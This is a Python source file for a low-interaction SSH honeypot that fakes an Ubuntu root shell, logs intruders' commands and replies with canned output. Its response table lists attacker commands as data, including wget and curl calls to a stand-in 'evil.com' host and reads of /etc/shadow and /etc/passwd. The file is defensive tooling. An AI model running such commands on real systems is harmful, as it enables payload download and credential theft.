"""
honeypot.py
-----------
Low-Interaction SSH Honeypot — Main Entry Point

Usage:
    python3 honeypot.py [--port 2222] [--host 0.0.0.0] [--keyfile server.key] [--log honeypot.log]

All events are logged to honeypot.log by default.
"""

import argparse
import logging
import socket
import sys
import threading
import time

import paramiko
from paramiko_server import HoneypotServer

# ── Logging ──────────────────────────────────────────────────────────────────

def setup_logging(log_file: str):
    fmt = "%(asctime)s | %(levelname)-8s | %(message)s"
    logging.basicConfig(
        level=logging.INFO, format=fmt, datefmt="%Y-%m-%d %H:%M:%S",
        handlers=[logging.FileHandler(log_file), logging.StreamHandler(sys.stdout)],
    )

logger = logging.getLogger("honeypot")

# ── Fake shell ────────────────────────────────────────────────────────────────

FAKE_RESPONSES = {
    # Identity / recon
    "whoami":                   "root",
    "id":                       "uid=0(root) gid=0(root) groups=0(root)",
    "uname -a":                 "Linux ubuntu 5.15.0-105-generic #115-Ubuntu SMP Mon Apr 15 03:13:36 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux",
    "uname -r":                 "5.15.0-105-generic",
    "hostname":                 "ubuntu",
    "pwd":                      "/root",

    # Filesystem
    "ls":                       "snap",
    "ls -la":                   "total 36\ndrwx------ 5 root root 4096 Apr 15 10:22 .\ndrwxr-xr-x 20 root root 4096 Apr 15 10:00 ..\n-rw-r--r-- 1 root root 3106 Oct 15 2021 .bashrc\n-rw-r--r-- 1 root root  161 Jul  9 2019 .profile\ndrwx------ 2 root root 4096 Apr 15 10:01 .ssh\ndrwxr-xr-x 3 root root 4096 Apr 15 10:22 snap",
    "ls /":                     "bin  boot  dev  etc  home  lib  lib32  lib64  libx32  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var",
    "ls /tmp":                  "",
    "ls /etc":                  "apt  bash.bashrc  cron.d  crontab  environment  fstab  group  hostname  hosts  init.d  issue  modules  os-release  passwd  profile  resolv.conf  shadow  ssh  sudoers  sysctl.conf",
    "cat /etc/passwd":          "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\nubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash",
    "cat /etc/shadow":          "root:$6$xyz$fakehashabcdef1234567890abcdef:19000:0:99999:7:::\nubuntu:!:19000:0:99999:7:::",
    "cat /etc/os-release":      'NAME="Ubuntu"\nVERSION="20.04.6 LTS (Focal Fossa)"\nID=ubuntu\nID_LIKE=debian\nPRETTY_NAME="Ubuntu 20.04.6 LTS"',
    "cat /etc/issue":           "Ubuntu 20.04.6 LTS \\n \\l",
    "cat /proc/cpuinfo":        "processor\t: 0\nvendor_id\t: GenuineIntel\ncpu family\t: 6\nmodel name\t: Intel(R) Xeon(R) CPU E5-2676 v3 @ 2.40GHz\ncpu MHz\t\t: 2400.072\ncache size\t: 30720 KB",
    "cat /proc/meminfo":        "MemTotal:        1007876 kB\nMemFree:          512444 kB\nMemAvailable:     731220 kB",
    "free -m":                  "              total        used        free\nMem:            984         241         512\nSwap:             0           0           0",
    "df -h":                    "Filesystem      Size  Used Avail Use% Mounted on\n/dev/xvda1       20G  3.1G   17G  16% /\ntmpfs           493M     0  493M   0% /dev/shm",

    # Network
    "ifconfig":                 "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.0.1.42  netmask 255.255.255.0  broadcast 10.0.1.255\n        ether 02:42:ac:11:00:02  txqueuelen 1000  (Ethernet)\nlo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536\n        inet 127.0.0.1  netmask 255.0.0.0",
    "ip a":                     "1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500\n    inet 10.0.1.42/24 brd 10.0.1.255 scope global eth0",
    "ip route":                 "default via 10.0.1.1 dev eth0\n10.0.1.0/24 dev eth0 proto kernel scope link src 10.0.1.42",
    "netstat -tulnp":           "Proto  Local Address     Foreign Address   State       PID/Program\ntcp    0.0.0.0:22        0.0.0.0:*         LISTEN      512/sshd\ntcp    0.0.0.0:80        0.0.0.0:*         LISTEN      891/apache2",
    "ss -tulnp":                "Netid  State   Local Address:Port  Peer Address:Port  Process\ntcp    LISTEN  0.0.0.0:22         0.0.0.0:*          users:((\"sshd\",pid=512,fd=3))",

    # Processes
    "ps aux":                   "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot         1  0.0  0.1  37400  5788 ?        Ss   10:00   0:01 /sbin/init\nroot       512  0.0  0.2  72300  5904 ?        Ss   10:00   0:00 /usr/sbin/sshd -D\nroot       891  0.0  0.3 185928  7632 ?        Ss   10:00   0:00 /usr/sbin/apache2",
    "top":                      "top - 17:22:01 up  7:22,  1 user,  load average: 0.00, 0.00, 0.00\nTasks:  73 total,   1 running,  72 sleeping,   0 stopped,   0 zombie",
    "w":                        " 17:22:01 up  7:22,  1 user,  load average: 0.00\nUSER     TTY  FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\nroot     pts/0 10.0.1.1        17:20    0.00s  0.01s  0.00s w",
    "last":                     "root     pts/0        10.0.1.1         Mon Apr 15 17:20   still logged in\nreboot   system boot  5.15.0-105-gene  Mon Apr 15 10:00 - 17:22  (07:22)",

    # Package / system
    "which python3":            "/usr/bin/python3",
    "which wget":               "/usr/bin/wget",
    "which curl":               "/usr/bin/curl",
    "which nc":                 "/usr/bin/nc",
    "which nmap":               "",
    "apt list --installed":     "Listing... Done\nbash/focal,now 5.0-6ubuntu1.2 amd64 [installed]\ncoreutils/focal,now 8.32-4ubuntu0.1 amd64 [installed]\nopenssh-server/focal-updates,now 1:8.2p1-4ubuntu0.11 amd64 [installed]",

    # Attacker favourites that should "seem to work" but do nothing
    "wget http://evil.com/malware": "--2024-04-15 17:22:05--  http://evil.com/malware\nResolving evil.com... failed: Name or service not known.",
    "curl http://evil.com":     "curl: (6) Could not resolve host: evil.com",
    "crontab -l":               "no crontab for root",
    "cat /root/.bash_history":  "ls\nuname -a\ncat /etc/passwd\nifconfig\nwhoami",
    "env":                      "SHELL=/bin/bash\nPWD=/root\nLOGNAME=root\nHOME=/root\nLANG=en_US.UTF-8\nUSER=root\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
    "history":                  "    1  ls\n    2  uname -a\n    3  cat /etc/passwd\n    4  ifconfig\n    5  whoami",
}

FAKE_PROMPT  = b"root@ubuntu:~# "
WELCOME_MSG  = (
    b"\r\nWelcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.15.0-105-generic x86_64)\r\n"
    b"\r\n"
    b" * Documentation:  https://help.ubuntu.com\r\n"
    b" * Management:     https://landscape.canonical.com\r\n"
    b"\r\n"
    b"Last login: Mon Apr 15 10:01:33 2024 from 185.220.101.45\r\n"
    b"\r\n"
)

# ── Session handler ───────────────────────────────────────────────────────────

def handle_session(channel, client_ip: str):
    channel.send(WELCOME_MSG)
    channel.send(FAKE_PROMPT)
    buf = b""
    try:
        while True:
            data = channel.recv(1024)
            if not data:
                break
            for byte in [bytes([b]) for b in data]:
                if byte in (b"\r", b"\n"):
                    cmd = buf.decode("utf-8", errors="replace").strip()
                    channel.send(b"\r\n")
                    if cmd:
                        logger.info("COMMAND | ip=%s | cmd=%s", client_ip, cmd)
                        if cmd in ("exit", "logout", "quit"):
                            channel.send(b"logout\r\n")
                            return
                        resp = FAKE_RESPONSES.get(cmd, f"-bash: {cmd.split()[0]}: command not found")
                        channel.send((resp + "\r\n").encode())
                    buf = b""
                    channel.send(FAKE_PROMPT)
                elif byte == b"\x7f":
                    if buf:
                        buf = buf[:-1]
                        channel.send(b"\b \b")
                elif byte == b"\x03":
                    channel.send(b"^C\r\n")
                    buf = b""
                    channel.send(FAKE_PROMPT)
                else:
                    buf += byte
                    channel.send(byte)
    except Exception as e:
        logger.info("SESSION_ERROR | ip=%s | %s", client_ip, e)
    finally:
        logger.info("DISCONNECT | ip=%s", client_ip)
        channel.close()

# ── Connection handler ────────────────────────────────────────────────────────

def handle_connection(client_sock: socket.socket, client_ip: str, host_key):
    logger.info("CONNECT | ip=%s", client_ip)
    transport = None
    try:
        transport = paramiko.Transport(client_sock)
        transport.local_version = "SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5"
        transport.add_server_key(host_key)
        server = HoneypotServer(client_ip)
        transport.start_server(server=server)
        channel = transport.accept(30)
        if channel is None:
            logger.warning("NO_CHANNEL | ip=%s", client_ip)
            return
        server.shell_ready.wait(timeout=15)  # wait until shell request received
        if not server.shell_ready.is_set():
            logger.warning("SHELL_TIMEOUT | ip=%s | channel never got shell request", client_ip)
        handle_session(channel, client_ip)
    except paramiko.SSHException as e:
        logger.warning("SSH_ERROR | ip=%s | %s", client_ip, e)
    except Exception as e:
        logger.warning("ERROR | ip=%s | %s", client_ip, e)
    finally:
        if transport:
            transport.close()
        client_sock.close()

# ── Main ──────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(description="Low-Interaction SSH Honeypot")
    parser.add_argument("--host",    default="0.0.0.0")
    parser.add_argument("--port",    default=2222, type=int)
    parser.add_argument("--keyfile", default="server.key")
    parser.add_argument("--log",     default="honeypot.log")
    args = parser.parse_args()

    setup_logging(args.log)

    try:
        host_key = paramiko.RSAKey(filename=args.keyfile)
        logger.info("Loaded host key: %s", args.keyfile)
    except FileNotFoundError:
        logger.error("Host key not found! Run:  bash generate_keys.sh")
        sys.exit(1)

    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_sock.bind((args.host, args.port))
    server_sock.listen(100)

    logger.info("=" * 60)
    logger.info("SSH Honeypot listening on %s:%d", args.host, args.port)
    logger.info("Logging to: %s", args.log)
    logger.info("Press Ctrl+C to stop.")
    logger.info("=" * 60)

    try:
        while True:
            client_sock, addr = server_sock.accept()
            threading.Thread(
                target=handle_connection,
                args=(client_sock, addr[0], host_key),
                daemon=True,
            ).start()
    except KeyboardInterrupt:
        logger.info("Honeypot stopped.")
    finally:
        server_sock.close()

if __name__ == "__main__":
    main()
